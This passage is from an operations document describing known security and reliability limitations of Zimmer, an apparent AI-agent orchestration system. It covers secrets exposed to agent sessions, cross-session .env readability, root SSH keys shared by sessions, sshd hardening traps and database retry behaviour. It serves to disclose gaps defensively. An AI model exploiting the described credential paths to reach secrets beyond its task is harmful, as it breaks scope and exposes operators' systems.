Errors do get a real boundary: staging and production point at different GlitchTip projects, because a
DSN selects a project and GlitchTip's alert rules are per-project with no environment filter.

### Nothing prevents a staging error from paging production's alert channel

The separation between staging and production telemetry is the `deployment.environment` attribute, and
it only works if the *consumer* honors it. An alert rule that selects on `{service.name="zimmer"}`
alone matches staging records identically to production ones. Zimmer emits the label correctly; it
cannot enforce that the alert rules on the other side filter by it. Those rules live in a separate
repository.

### Injected files are excluded from commits, not free of secrets

`InjectedFilesGitGuard` keeps the files a prepare writes (`.mcp.json`, `.env`, `.claude/`,
`.codex/` and the rest) out of `git add -A` and `git commit -a` in every clone. See
[Injected files stay out of the clone's commits](/air/zimmer-integration/#injected-files-stay-out-of-the-clones-commits).
What it does not do:

- **`git add -f` still stages them.** The guard is an exclude, not a lock. An agent that forces a
  file in publishes what is in it.
- **The credentials are still in the files as literal text, unless a switch says otherwise.** By
  default the post-processors resolve every `${VAR}` into the value it names, and the strad bearer
  token and the session's `X-API-Key` among them.
  [`ZIMMER_SECRETS_OUTSIDE_CLONE`](/sessions/spawning/#secrets-outside-the-clone-zimmer_secrets_outside_clone)
  has each runtime read them from its environment at launch instead. It is off by default.
- **An `AGENTS.override.md` in the working directory hides Zimmer's section from Codex.** Codex reads one
  instructions file per directory and prefers that name, and Zimmer writes its section to `AGENTS.md`.
- **A tracked `AGENTS.md` still takes Zimmer's section.** On Codex, Zimmer appends the orchestrator
  prompt to a repository's own `AGENTS.md`, and `git commit -a` commits that. The prompt is not a
  credential, but it is not the repository's either.
- **A whole injected directory is excluded, including what the agent adds to it.** `.claude/`,
  `.codex/`, `.pi/` and `.agents/skills/` are excluded entire rather than file by file, since Claude
  Code and the adapters write more there than Zimmer can list. A session asked to add a
  `.claude/commands/` file or a skill to a repository that ships them has to `git add -f` it. On
  Codex the same goes for a new `AGENTS.md`.
- **A skip-worktree file holds still.** A tracked `.mcp.json` the guard marked keeps Zimmer's
  version through a `git pull` that changes it upstream, and git refuses a checkout that would
  overwrite it. `git update-index --no-skip-worktree <path>` releases it. That includes a tracked
  `.claude/settings.json`. AIR writes its hook entries into that file, so a session's own edits to
  it stop showing in `git status` too.

### Secrets outside the clone are still in the agent's environment

[`ZIMMER_SECRETS_OUTSIDE_CLONE`](/sessions/spawning/#secrets-outside-the-clone-zimmer_secrets_outside_clone)
keeps resolved secrets out of every file under a session's working folder. It does not take them
away from the agent:

- **The values are in the runtime's process environment**, so `env`, `printenv` and
  `/proc/self/environ` show them, and so does every Bash command the agent runs. On Claude Code and
  Pi, stdio MCP servers inherit that whole environment. The self-session API key used to be only in
  the session's MCP config; with the switch on it is in the environment instead. The agent could
  read it before and can read it now. What changes is that a search of the working folder no longer
  finds it. Short-lived per-session credentials are what shrink this, not where the value is put.
- **Without [per-session uids](#per-session-uids-are-opt-in-and-claude-code-only)
  the secrets directory is readable by path.** The agent runs as the app's own user, so it can open
  `~/.zimmer/session-secrets/<id>/` if it goes looking. Under `ZIMMER_SESSION_UID` that directory is
  not handed to the session's uid, so the session cannot read it at all. The values still reach it
  through its environment.
- **Transcripts keep what they already hold.** A value an agent printed before the switch was on is
  still in that transcript.
- **Some fields cannot be forwarded.** Codex reads no placeholder, and Pi reads none in `command`. A
  secret in such a field is written into the config as a value, and so is a Codex env name that the
  session's own environment sets or clears (`GITHUB_TOKEN`, `DATABASE_URL`, …) or that two servers read
  with different values. The prepare logs a warning naming each. One shape is handled: AIR writes a
  renamed or partial stdio variable (`OP_SERVICE_ACCOUNT_TOKEN = "${OP_TOKEN_RO}"`) for Codex as a
  `sh -c` shim whose double-quoted rebindings the shell expands, so those keep their placeholder and
  Codex forwards the value through `env_vars` (into the whole `codex` process, as below). A secret in
  the shim's single-quoted command or args after `exec` is still written as a value.
- **A Codex server's credential reaches the whole `codex` process.** Codex forwards a stdio variable
  only under the name its server reads, so `SLACK_BOT_TOKEN` for one server is in the environment of
  every command the agent runs. With the switch off it was in that server's table in the config file
  instead.
- **Hook configs are left unresolved.** `air prepare` runs without its secrets transform, which also
  resolved `${VAR}` inside hook definitions. A hook command still works, since its shell expands
  `${VAR}` from the environment. A `${VAR}` anywhere else in a hook's config is passed through as
  written. No catalog hook uses one today.
- **Staging's deploy workflow has no input for it yet.** Turning it on there means setting the
  variable in the deploy environment by hand.
- **It has not run in production.** Each runtime has been seen sending a placeholder's value from its
  environment (Claude Code 2.1.346, Codex 0.146.0, Pi 0.84.4 with `pi-mcp-adapter`), against a local
  listener and fake values.

### A clone's `.env` is scoped to its artifacts, which is not the same as scoped to what it can reach

A session clone's `.env` no longer carries the deployment's whole credential bundle. It carries the
secrets that session's own MCP servers, skills and hooks declare — see
[What reaches a session clone's `.env`](/operate/provisioning/#what-reaches-a-session-clones-env) — so a
session provisioned with `grafana` holds `GRAFANA_SERVICE_ACCOUNT_TOKEN` and nothing else, and
`SLACK_BOT_TOKEN` is absent from every clone whose session was not given a Slack server.

Three things that scope does **not** claim:

- **A session that *is* given a Slack server holds a live bot token**, and anything it runs can post,
  edit or delete as the real bot in any channel the bot is in. Least privilege moved the question from
  "every session" to "which sessions", it did not answer it. The answer is
  [the inference that picks a session's servers](/air/mcp-servers/), which is a judgement call, not a
  mechanism.
- **The scope is derived from declarations, not from use.** A catalog entry that reads a credential it
  does not name in `${VAR}` — or a skill that names one without a `$` — is invisible to it. Both fail
  toward writing fewer keys, which is the right direction and still a gap between what an artifact
  needs and what the rule can see.
- **A session can read every other session's clone.** Every clone is `0600`, owned by `rails`, under
  one `~/.zimmer/clones` directory, and every agent process runs as `rails` — so a session with no Slack
  server can still `cat` the `.env` of a sibling that has one. The scope limits what a session is
  *handed*, not what it can *reach*; the same-Unix-user boundary is the one described for elicitation
  tokens below, and closing it needs a per-session user or a filesystem namespace, which Zimmer does
  not have.
- **`CliSpawnEnv`'s denylist is still a denylist.** It clears every secret the deployment hands the
  worker (`SCRUBBED_SECRET_ENV_VARS`), and a test fails when a new `env.secret` lands in
  `config/deploy*.yml` without a decision. Everything else in the worker's own environment is
  inherited verbatim by an agent process. An allowlist would be stricter, but the worker's
  environment is also written by the image, `bin/docker-entrypoint` (it exports `LD_PRELOAD`) and the
  private deploy companion, none of which this repo can enumerate, so an allowlist would drop
  variables sessions rely on without anything saying so. See
  [agents run unsandboxed](#agents-run-unsandboxed-on-the-app-host) for what is still inherited, and
  why.

What it does close is [#372](https://github.com/tadasant/zimmer/issues/372)'s worked case. An agent's
shell has no `RAILS_ENV`, so a clone that boots Zimmer boots it as `development`; in
[#272](https://github.com/tadasant/zimmer/issues/272) such a clone registered development's cron table,
probed the approval endpoint at `http://localhost:3000` where nothing was listening, and paged the
production `#alerts` channel every five minutes — every throttle that should have capped it at one
message was cache-backed, and the clone could not reach the cache. That needed two things: a Zimmer
that would page, and a token to page with. The first is now a DSN `CliSpawnEnv` strips from every agent
shell ([only the deployed environments may page](/operate/background-jobs/#who-is-allowed-to-page)); the
second is now absent from the clone unless the session was given a Slack server.

### SSH hardening only reaches a droplet that is rebuilt

SSH is now [tailnet-only](/operate/ssh-access/#ssh-is-tailnet-only): the firewall opens no public
TCP port, real OpenSSH listens on a tailnet-only `:2222`, and sshd takes password auth off. But two of
those three land through **cloud-init**, and the droplet carries `ignore_changes = [user_data]` — so
they only reach a box that is *rebuilt*.

The firewall change is the exception and the one that matters most: it is a plain resource, so a
normal `terraform apply` closes public `:22` on the existing droplet immediately. What waits for a
rebuild is the `:2222` listener and the `PasswordAuthentication no` drop-in. Until then a long-lived
droplet keeps whatever sshd posture it booted with — which, on an Ubuntu cloud image, is
**`PermitRootLogin yes` + `PasswordAuthentication yes`** (see below).

Deploy with `recreate_droplet: true` to force the rebuild, or apply the two files by hand and let the
next rebuild converge.

### A droplet built before the `ssh_keys` fix does not present its pinned host key

`ssh_host_ed25519_key` used to be installed with `write_files`, which cloud-init's `ssh` module
deletes right afterwards, so no droplet built with it ever presented the pinned key. The template now
hands the key to that module as `ssh_keys`, which it writes after deleting. That reaches only a droplet
created from now on, because `user_data` is under `ignore_changes`. A long-lived droplet built with
the pin set keeps serving the key cloud-init generated for it. Its first rebuild switches to the
pinned key, so every client that trusted the generated one on first use sees one host-key-changed
warning. After that the key stays fixed across rebuilds. Staging is unaffected: it leaves the
variable empty and pins its key from the deploy (`scripts/converge-ssh-identity.sh`).

### Neither the sshd config files nor `sshd -T` tell you what sshd is actually doing

Two independent traps, and they stack. Both bit this repo for real.

**The config files lie.** `/etc/ssh/sshd_config.d/60-cloudimg-settings.conf` says
`PasswordAuthentication no`. sshd takes the **first** value it sees for a keyword, and cloud-init
writes `PasswordAuthentication yes` into `50-cloud-init.conf`, which sorts first — so `60`'s `no`
never won, and root password auth was genuinely accepted on both droplets while the file said
otherwise. That is why the hardening drop-in is `10-hardening.conf`: it has to sort *before* `50`.

**`sshd -T` also lies** — it is a fresh *parse* of the config on disk, not a readout of the running
daemon. Ubuntu's `ssh.socket` is `Accept=no`, so it hands its sockets to **one long-lived `sshd -D`**
that parsed its config once, at start. Write a hardening drop-in without restarting `ssh.service` and
`sshd -T` will cheerfully report `passwordauthentication no` while the live daemon keeps taking
passwords. This is exactly what happened when the fix was first applied to production by hand.

The only honest check is what the daemon *advertises on the wire*:

```bash
ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password -p 2222 root@<host>
# key-only  ->  Permission denied (publickey).
# still bad ->  Permission denied (publickey,password).
```

### Production's forced root-password expiry has no converge path

🔴 DigitalOcean force-expires root's password on any droplet created without a DO-registered SSH key —
which is the deliberate posture here — and `pam_unix` then rejects
[every real-OpenSSH session on `:2222`](/operate/ssh-access/#digitalocean-force-expires-roots-password-and-that-rejects-every-openssh-session)
*after* publickey auth succeeds. cloud-init clears it at first boot, and
`scripts/clear-root-password-expiry.sh` repairs a box that already exists — including one whose
password DigitalOcean's **Reset root password** flow has just re-expired.

The staging deploy runs that script on every deploy. **Production's deploy workflow is not in this
repo** (it lives in the private mirror), so nothing converges production. Production's OpenSSH works
today only by accident: its root password happened to be changed at some point, which reset `lastchg`.
Rebuild it and it comes up broken, exactly like staging did.

Run the script by hand from a tailnet host — `scripts/clear-root-password-expiry.sh zimmer` — or add
the step to the mirror's workflow.

Tracked in [#151](https://github.com/tadasant/zimmer/issues/151).

### An agent session's SSH key is root on every host it can reach, and no session is scoped

The [operator SSH key](/operate/provisioning/#the-ssh-identity-an-agent-session-holds) that agent
sessions authenticate with is authorized for `root` — there is no unprivileged SSH user on a Zimmer
box. It opens staging, the observability host, and the CI runner, at full privilege, from any session.

There is **no per-session scoping**. Every session in the worker container inherits the same key, so
"which sessions may SSH where" is not a question Zimmer can answer: they can all go everywhere the key
goes. The only real control is which hosts authorize the key, and that is a per-host decision made
outside the app.

That control is used in exactly one place, and it is the important one: **production does not
authorize the key**. A session runs *on* production, and a session with root on its own host can take
the orchestrator down with itself inside the blast radius. Staging is disposable, so the same key
there is an accepted trade. See [who is authorized where](/operate/ssh-access/#who-is-authorized-where)
— and do not reconcile the two lists.

### Admin keys are add-only

`admin_ssh_pubkeys` appends to `/root/.ssh/authorized_keys` and never prunes. **Removing** a key from
the list does not revoke it from a running droplet — that needs a rebuild or a manual edit. Adding
does not reach a running droplet either (the list rides `user_data`, which cloud-init reads once at
creation), so the variable is really "who gets authorized on the next rebuild", not a live
access-control list. On staging the deploy closes that half: [every `deploy-staging` run appends
`ADMIN_SSH_PUBKEYS` and `STRAD_SSH_PUBKEY` live](/operate/ssh-access/#the-ssh-identity-is-converged-on-every-deploy).
It appends only, too, so removal is still a rebuild or a by-hand edit. Production converges from its
own file in the private repo.

### Staging's admin key list is invisible state in an Actions variable

Staging's `admin_ssh_pubkeys` comes from the `ADMIN_SSH_PUBKEYS` repository variable, not from the
committed `staging.tfvars.example` — the file is copied verbatim into every deploy, and this repo is
public, so a key in it would be [authorized for `root` on every fork's
droplet](/operate/ssh-access/#operator-keys). The cost of moving it is that the list now lives
somewhere no diff shows: a repository setting, editable by anyone with admin, reviewed by nobody.

Unset — or set to `[]` — it falls through to an empty list, and that failure is silent in the
direction that matters. The deploy still succeeds (Kamal carries its own key), health checks still
pass, and the box is still reachable over Tailscale SSH on `:22` — only the publickey door on `:2222`
is gone, which nothing exercises until an `ssh-*` MCP server inside a session fails to attach. And
because the list rides cloud-init, an unset variable only bites on the rebuild that consumed it, long
after it was unset.

The deploy prints the effective list — key count and each key's comment — on every run, and warns
when it is empty, more loudly when `recreate_droplet` is on. That makes it a line in the log rather
than a discovery, but it is still a log nobody reads on a green deploy.

### A rebuilt droplet has exactly one fallback door, and it is the DigitalOcean console

The firewall now permits **zero public TCP**. On a `recreate_droplet` rebuild, if `tailscale up` fails
— an expired or exhausted auth key is the likely way, and the key is frozen into `user_data` at first
boot (the staging deploy mints a fresh key per run from `TS_OAUTH_CLIENT_ID`/`TS_OAUTH_SECRET`, so
this bites only when that client is unset and the 90-day `TAILSCALE_AUTH_KEY` fallback has lapsed, as
it did on 2026-10-08) — then there is no tailnet, so no Tailscale SSH; `:2222` is unreachable from outside the tailnet;
there is no public `:22`; and Kamal cannot reach the box either. `runcmd` has no `set -e`, so the boot
completes "successfully" regardless.

Before setting `recreate_droplet: true`, confirm (a) the deploy's Terraform step logs that it minted a
key (or, without the OAuth client, that `TAILSCALE_AUTH_KEY` is valid and not exhausted),
and (b) you can actually log into the DigitalOcean web console for the droplet.

That console door has a catch. cloud-init deletes root's password (`usermod -p '*'`) — it must, or
[pam_unix rejects every OpenSSH session](/operate/ssh-access/#digitalocean-force-expires-roots-password-and-that-rejects-every-openssh-session) —
so there is no password to type at a console login prompt. Getting one means DigitalOcean's **Reset
root password**, which mails a new one *and* force-expires it again (`lastchg=0`). So the reset that
buys you a console also re-breaks `:2222` until the next staging deploy converges it, or until
`scripts/clear-root-password-expiry.sh` is run against the box.

### A node can report Online while every connection to it times out

`tailscale status` and the Tailscale API both answer from the **control plane**: `Online`,
`connectedToControl` and `lastSeen` say the node is holding its control connection, not that a packet
can reach it. Those are different things, and they come apart under load. A host thrashing on memory
starves `tailscaled` of the CPU it needs to service the data path, so every connection — `:22`, `:2222`,
HTTP over the tailnet — times out with no TCP handshake at all, for minutes at a stretch, while the
control connection (long-lived, cheap, already established) keeps reporting the node perfectly healthy.

The failure looks like a network fault and is actually a capacity fault. Two things mislead you:

- **`Connection timed out`, not `refused`.** Nothing is rejecting the connection, so it reads like a
  firewall or a routing problem. It is neither.
- **Every control-plane check passes.** The deploy's `Prepare Kamal SSH + resolve host` step gates on
  `.Online==true` from `tailscale status --json`, so it resolves the host successfully and the *next*
  step fails to reach it seconds later. The Tailscale API agrees throughout, reporting
  `connectedToControl: true` with a current `lastSeen`.

`scripts/clear-root-password-expiry.sh` distinguishes the two cases and says which one it hit, because
its advice differs: an unreachable host is not a broken password, so there is nothing to repair by
hand. When you see that message, look at the host's memory and load — start with `dmesg -T | grep -i
"killed process"` — rather than at its SSH configuration. Note that the outage clears on its own in a
few minutes, so `:22` answering by the time you investigate does not mean the deploy failed spuriously.

Tracked in [#469](https://github.com/tadasant/zimmer/issues/469).

### 🔴 The database's connection ceiling is a plan property, and Terraform will not raise it for you

Zimmer's connection promise is derived and checked ([the connection
budget](/operate/deploying/#the-database-connection-budget)), but the *other* half — the number of
slots the cluster actually has — is fixed by the DigitalOcean plan slug, and Terraform holds the
production cluster as a data source on purpose, so it has no resize path. All Terraform can do is
refuse to plan against a cluster that is too small, which is what its `lifecycle.postcondition` does.

The order of operations is therefore: **resize the cluster first, deploy second.** A cluster that
cannot serve the budget fails `terraform apply` with the `doctl databases resize` command in the error
message. Promoting the cluster to a managed resource (with `prevent_destroy` and a one-time
`terraform import`) would let Terraform do the resize itself, at the cost of giving it a destroy path
over the one irreplaceable resource in the system. That trade has not been made.

### PgBouncer is not an option here, whatever the connection math says

The reflex for connection exhaustion is a transaction-mode pooler, and DigitalOcean ships one. It does
not work for Zimmer, for two independent reasons:

- **GoodJob forbids it.** Its README is explicit: *"GoodJob is not compatible with PgBouncer in
  transaction mode"* — it uses connection-based advisory locks and `LISTEN`/`NOTIFY`, both of which
  need a full session. The escape hatch (`lock_strategy = :skiplocked` plus
  `enable_listen_notify = false` plus `advisory_lock_heartbeat = false`) is marked experimental and
  trades away the dead-worker detection that reclaims a Zimmer agent session whose worker died.
- **It would not create headroom anyway.** A DigitalOcean pool's backend connections are allotted *out
  of* the cluster's `max_connections`, not on top of it. Pooling the `web` role — the one role whose
  connections are short-lived enough to multiplex — would save a handful of slots on a process that
  only wants eight.

Session-mode pooling maps clients 1:1 onto backends, so it buys nothing at all. The lever is the plan.

### Terraform's connection check sees the repo, not the container

`app_required_backends` in `infra/terraform/main.tf` is a literal, kept equal to
`ConnectionBudget.required_backends` by a test — so changing the app's **defaults** moves the guard
with them. Changing them through the **environment** does not: raise `GOOD_JOB_AGENTS_THREADS` or
`DB_POOL` in `config/deploy.production.yml` and the app's real promise grows while Terraform keeps
validating the old number and passes.

Nothing sets those variables today, so the shipped numbers are correct. The check that *does* see the
running configuration is `bin/rails db:connection_budget` — it reads the actual process env and the
actual server, and exits non-zero when they don't fit. Run it in the container, not on your laptop.

### A saturated `cable` pool would degrade silently

`BroadcastService` rescues every broadcast failure and deliberately does not re-raise — a failed Turbo
Stream must not kill the agent job that emitted it (`BroadcastService#broadcast_with_retry`), and a
circuit breaker opens after five failures. Since
[#524](https://github.com/tadasant/zimmer/issues/524) that covers *every* broadcast in the app,
model-side callbacks included, so there is nowhere left that a dropped cable write surfaces as an
exception. That is the right call for the job, but it means the
`cable` pool is the one pool whose exhaustion produces no error: the symptom is UI updates that stop
arriving while the session itself runs fine. The UI at least admits it now — an open breaker lights
the "Live updates paused" banner (see
[Background jobs](/operate/background-jobs/#the-circuit-breaker-on-the-ui)) — but the banner reports
the breaker, not the pool, so diagnosing *why* still means reading the logs.

The pool is sized at 3 because `solid_cable` leases per `INSERT` and returns the connection, and only
~2% of broadcasts also run an autotrim transaction (`SolidCable::TrimJob`, a SKIP-LOCKED delete of ≤100
rows) — so saturating it would take thousands of broadcasts per second, and twelve agent sessions
produce single or double digits. If that estimate is ever wrong, the failure will be quiet. Raise
`CABLE_DB_POOL` and `app_required_backends` together.

### The database retry helpers hold a thread longer when the pool is full

`DatabaseRetry` (`app/jobs/concerns/database_retry.rb`) and `ControllerDatabaseRetry`
(`app/controllers/concerns/controller_database_retry.rb`) retry `PG::ConnectionBad`,
`PG::UnableToSend`, `ActiveRecord::ConnectionNotEstablished`, `ActiveRecord::ConnectionFailed` and
`ActiveRecord::Deadlocked`. `ConnectionFailed` is the one covering a connection that dies *while a
statement is in flight* — what a Postgres restart, a failover or an admin disconnect looks like from
the caller ([#779](https://github.com/tadasant/zimmer/issues/779)). The list lives in `DatabaseRetry`;
`ControllerDatabaseRetry` points its constant at it rather than keeping a second copy.

The list stops at `ConnectionFailed` and does not climb to its parent `ActiveRecord::QueryAborted`,
which also covers `StatementTimeout`, `QueryCanceled` and `AdapterTimeout`. Those say the database is
alive and the query was too slow, so they must keep propagating: `ApplicationJob` has its own
`retry_on ActiveRecord::StatementTimeout` with proper backoff, and `ControllerDatabaseRetry`'s
give-up path *renders* a friendly 503 rather than re-raising, so a timeout on the list would be
swallowed outright.

The helpers deliberately do *not* reconnect by hand
([#708](https://github.com/tadasant/zimmer/issues/708)): `ActiveRecord::ConnectionTimeoutError` (the
pool is full) inherits from `ActiveRecord::ConnectionNotEstablished` (this connection is broken), so a
reconnect keyed on the parent class fires on exhaustion — leasing a *sticky* connection out of an
already empty pool, and on a GoodJob thread tearing down the Postgres session holding the job's
advisory lock. Recovery is Active Record's job anyway: the adapter verifies and reconnects a
connection it is not confident about, so re-running the block is all the helper has to do.

That last part holds only outside a *materialized* transaction. `reconnect_can_restore_state?` is
`transaction_manager.restorable? && !@raw_connection_dirty`
(`activerecord/lib/active_record/connection_adapters/abstract_adapter.rb`), so a block that has
already written inside an open transaction gets no reconnect — every attempt raises again and the
retry buys nothing but its own backoff. No caller nests that way today; the ordering to keep is
`with_db_retry` *outside* `transaction`, as `SessionsController` does.

**Retried blocks must be safe to run twice.** A connection can die after the server has made a
`COMMIT` durable but before the acknowledgement reaches the client, and that is indistinguishable
from a commit that never happened — so a retried write can apply twice. This is inherent to retrying
a lost connection at all and predates `ConnectionFailed` joining the list (`PG::ConnectionBad` has
the same property); what changed is that the common failover shape now actually reaches the retry.
Every `with_db_retry` block today is a single idempotent-enough statement — a metadata merge, an
`update!`, a budget record, a log insert — where a double-apply is at worst a duplicated log line.
Keep it that way: do not wrap a non-idempotent write, or anything with an external side effect, in
`with_db_retry`.

The cost of leaving the retry in place is time. Under exhaustion each attempt blocks for the pool's
`checkout_timeout` (unset in `config/database.yml`, so the 5s default), and all three attempts now
run: a caller can hold its Puma or GoodJob thread for roughly 16s (jobs, backoff `0.5s + 1s`) or 15s
(controllers, `0.3s + 0.6s`) before giving up, against roughly 10s when the reconnect aborted the
loop early. That is a thread held longer precisely when threads are scarce — accepted deliberately,
because the alternative was permanently removing a connection from the pool.

### A turn waits 90 seconds for a lost database, and no longer

Supervising an agent turn gets a longer budget than anything else. `AgentSessionJob` runs inside
`DatabaseRetry.outlast_outages`, where a lost connection is retried for up to 90 seconds instead of
three attempts. The agent process does not use that connection, so it keeps working through a managed
Postgres restart ([#1801](https://github.com/tadasant/zimmer/issues/1801)). Web requests and every
other job keep the short budget. So does pool exhaustion, which says the database is up, and so does a
connection lost inside an open transaction, which no amount of waiting brings back.

What that leaves:

- **An outage longer than 90 seconds still ends the job.** It fails and is reported. Its agent is left
  running and a new job re-attaches to it once the database is back. If the outage began between
  starting a process and recording its pid, that process is ended instead, since nothing could find it.
- **A connection lost while an exit is being answered ends the turn.** A recovery may already have
  started a replacement process by then, so the step is not repeated.
- **Resuming takes up to five minutes and is bounded.** `CleanupOrphanedSessionsJob` resumes a session
  that failed on a lost connection, three times at most with under 30 minutes between attempts. After
  that it stays `failed`, or parked with its prompt, and says so on its timeline. See
  [Lifecycle](/sessions/lifecycle/#a-turn-the-database-ended-is-resumed).
- **During an outage nobody watches the agent.** Its transcript and an exit are picked up afterwards.
- **A short outage is quieter in the logs.** A turn that waits one out logs warnings, where it used to
  log an error after 1.5 seconds. Web requests and other jobs still log errors throughout.

### Staging cannot exercise the managed-database path

Staging runs a `postgres:16` Kamal accessory on the droplet; only production has a managed cluster. So
staging *can* verify the app-side half of the connection budget — the pools each process opens, which
is where the 2026-07-13 defect lived — and it can verify the pools fit the server. It cannot exercise
the Terraform postcondition, the DigitalOcean plan ceiling, or a resize, because it has none of them.
The accessory's `max_connections=100` (the `postgres:16` default) happens to leave 97 usable backends,
the same as the `db-s-2vcpu-4gb` plan, which makes the comparison a fair one — but it is a
coincidence, not a guarantee, and nothing pins it.

### `DATABASE_SSLMODE` defaults to `require`, so a non-TLS Postgres must opt down explicitly

The default used to be `prefer`, which asks for TLS and accepts plaintext when the server does not
offer it, saying nothing either way — a deployment that lost TLS kept working, unencrypted, with
nothing to notice. The default is now `require`: TLS or no connection.

The edge that creates is the mirror image. A deployment pointed at a Postgres with `ssl = off` now
fails to connect at boot with `server does not support SSL, but SSL was required`, instead of
quietly proceeding. Every environment Zimmer ships already names its own value —
`config/deploy.production.yml` sets `require` for DigitalOcean Managed Postgres,
`config/deploy.staging.yml` sets `prefer` for the throwaway compose accessory,
`.agent-containers/.env.dev` sets `disable` — and `development`/`test` default to `prefer` via a
separate `local_default` anchor in `config/database.yml`, because local Postgres (Homebrew, the
GitHub Actions container, the compose `db`) ships with SSL off and `require` would refuse
every connection.

So the failure lands on a *self-hosted* deployment running its own non-TLS Postgres in the
`production` or `staging` Rails environment without setting the variable. The fix is one line of
config, and the error names itself — which is the trade: a loud failure you fix once, instead of a
silent plaintext connection you never learn about.

### Rebuilding staging costs a Let's Encrypt issuance, and there are only five a week

The custom-domain cert lives in exactly one place: on the droplet, pushed there by
[`domain-cert-staging`](/operate/deploying/#custom-domain-https-over-the-tailnet). A
`recreate_droplet` rebuild destroys the box, and with it the cert — so the chained cert job has to
issue a **fresh** one every single time. Let's Encrypt allows five certificates per exact set of
identifiers per 168 hours. The sixth rebuild in a week gets:

```text
acme: error: 429 :: urn:ietf:params:acme:error:rateLimited :: too many certificates (5) already
issued for this exact set of identifiers in the last 168h0m0s
```

Nothing about the droplet is wrong when this happens: cloud-init ran, Kamal deployed, the app answers
on the tailnet, and the `domain -> tailnet IP` A record is updated (the script upserts DNS *before* it
touches ACME). What is missing is TLS — `https://staging.zimmer.tadasant.com` fails to handshake until
the window rolls forward and `domain-cert-staging` is re-run. Reach the box by tailnet IP or MagicDNS
in the meantime.

So rebuilds are cheap, but not free: the fifth one in a week is the last that gets a cert. If you
expect several in a day — chasing a cloud-init change, say — count them.

`recreate_droplet` is no longer the only thing that spends one. Since
[#403](https://github.com/tadasant/zimmer/issues/403) the nightly teardown destroys staging on the
days nobody deploys to it, so **every teardown/deploy cycle is an issuance too** — see below.

### Staging's size fallback trusts the catalog, and stays in one region

[The droplet size is chosen](/operate/deploying/#the-droplet-size-is-chosen-before-the-apply) from
DigitalOcean's size catalog just before the apply. Four edges are left. Stock that runs out in
between, or a catalog that disagrees with the create call, still fails the deploy, and nothing retries
it with the next size. The region is fixed, so a region selling none of the listed sizes fails the
deploy too. And a droplet that landed on a fallback keeps it until it is torn down: the AMD and Intel
fallbacks list at $28 to $32 a month against $24. And a deploy whose tfvars change another
attribute that replaces the droplet (`region`, `ssh_key_fingerprints`) counts as keeping it, so its
size is passed without a catalog check and the replacement can still be refused after the destroy.

Production has no such fallback. Its Terraform runs from the companion repo and asks for exactly one
size.

### Staging's nightly teardown buys the idle bill back with a cold start

`teardown-staging.yml` runs nightly and destroys the staging droplet on the days nobody deployed to it
([#403](https://github.com/tadasant/zimmer/issues/403)). That is a **deliberate trade**, not a free
saving, and it is worth knowing which way it cuts before you plan a day in staging:

- The first `Deploy staging` after a teardown is a full `terraform apply` + cloud-init bootstrap +
  fresh cert, not a fast Kamal swap onto a warm box. **Nobody has measured how long that costs on the
  Kamal-era bootstrap** — every `terraform apply` in the recorded run history is a 5–6 second reconcile
  of a droplet that already existed, so there is no cold Kamal-era run to time. The closest evidence is
  the pre-Kamal, recreate-every-run flow, where creating the droplet took ~34s and the first health
  check waited a further ~5m for it to boot; today's cloud-init also installs sysbox, so the real
  number is likely higher. If it turns out to be painful, `RECENT_DEPLOY_HOURS` and the cron are two
  lines at the top of the workflow.
- Every teardown/deploy cycle spends one of Let's Encrypt's five certificates per 168 hours (above).
  Seven cycles in a week would leave two of them without HTTPS on the custom name.
- While staging is down, the `staging.zimmer.tadasant.com` A record still points at the destroyed
  box's tailnet IP. Nothing resolves there, and the next deploy upserts it. This was already true of
  a manual teardown; the nightly one just makes it common.

The guard is deliberately biased against destroying: an unreadable Terraform backend fails the run
rather than being read as "no droplet", and a GitHub API that will not say when staging was last
deployed to — including one answering `200` over a truncated body — is read as "in use". The failure
mode that remains is therefore the cheap one: a droplet kept for a day nobody wanted, about $0.80.

Two edges the guard reports but does not fix. It looks for the **droplet** specifically, so state
holding other resources and no droplet — a half-finished destroy, or a droplet deleted out of band —
is skipped every night; that includes `digitalocean_reserved_ip.zimmer`, which DigitalOcean bills
while it is unassigned. And a scheduled run cannot tell you the *reason* it skipped without you
opening it, though the verdict is written to the run summary as well as the log. Both take a manual
`Teardown staging` dispatch to clear.

### Double-suffixed Redis URL (fixed, but the sharp edge remains in production)

`REDIS_URL` names the Redis **server**, not a database — each environment config picks the index it
wants, and `production.rb` / `staging.rb` do it by building `"#{ENV["REDIS_URL"]}/0"`. So a `REDIS_URL`
that already ends in a database index becomes `redis://…:6379/0/0`, whose whole path redis-client reads
as the database number:

```text
ArgumentError (invalid value for Integer(): "0/0")
```

It does not raise at boot — the store is built lazily — so the stack comes up healthy and then every
`Rails.cache` call fails.

`config/deploy.yml` sets `REDIS_URL: redis://zimmer-redis:6379` — **no trailing `/0`** — so the app's
own suffixing produces a single, correct index. The trap caught the containerized dev stack anyway:
`.agent-containers/.env.dev` set `redis://redis:6379/0`, `development.rb` appended `/1`, and the
dashboard rendered as "Action Controller: Exception caught" because the lazy `<turbo-frame>` behind
`GET /clis/badge` 500ed and Turbo escalated it into a full page visit
([#822](https://github.com/tadasant/zimmer/issues/822)).

Development is now defensive — it passes `db: 1` rather than concatenating, so a `REDIS_URL` that names
a database is overridden instead of corrupted — and `test/config/redis_cache_database_test.rb` fails CI
if any committed `REDIS_URL` grows an index. **`production.rb` and `staging.rb` still concatenate**, so
the sharp edge is real for anyone who "helpfully" adds the `/0` back to a deploy config; the guard test
sweeps every `config/deploy*.yml` along with `.env.example`, `.agent-containers/.env.dev` and the value
CI exports. ([#20](https://github.com/tadasant/zimmer/issues/20))

### The Claude Code installer still runs in the background at boot — the spawn path just waits for it now

`bin/docker-entrypoint` backgrounds `bin/install-claude-code` and the Playwright browser install, because
running them in the foreground would hold Rails behind a 30s+ network operation until Kamal's
health check gave up. It now writes a readiness marker when that block finishes, and the spawn
path [waits on it](/sessions/spawning/#the-boot-tasks-readiness-gate) before launching a CLI.

What is left is the deliberate escape hatch. The wait is bounded by
`ZIMMER_BOOT_TASKS_TIMEOUT_SECONDS` (default 120, measured from process start), so if
the installer hangs, sessions spawn against whatever CLI is on disk rather than deadlocking the
worker. That case is loud — a warning in the session's own log and in the process log — but it is
still a session running on the previous deploy's CLI. Recovery respawns driven by
`ProcessLifecycleManager#handle_exit` (SIGTERM retry, context-length compaction) do not re-check
the gate; they only happen after a spawn that did.

Fixed in [#122](https://github.com/tadasant/zimmer/issues/122), which added the readiness gate. The
escape hatch above is what that fix deliberately left open.

### The tailnet reaper still no-ops without credentials — it just says so now

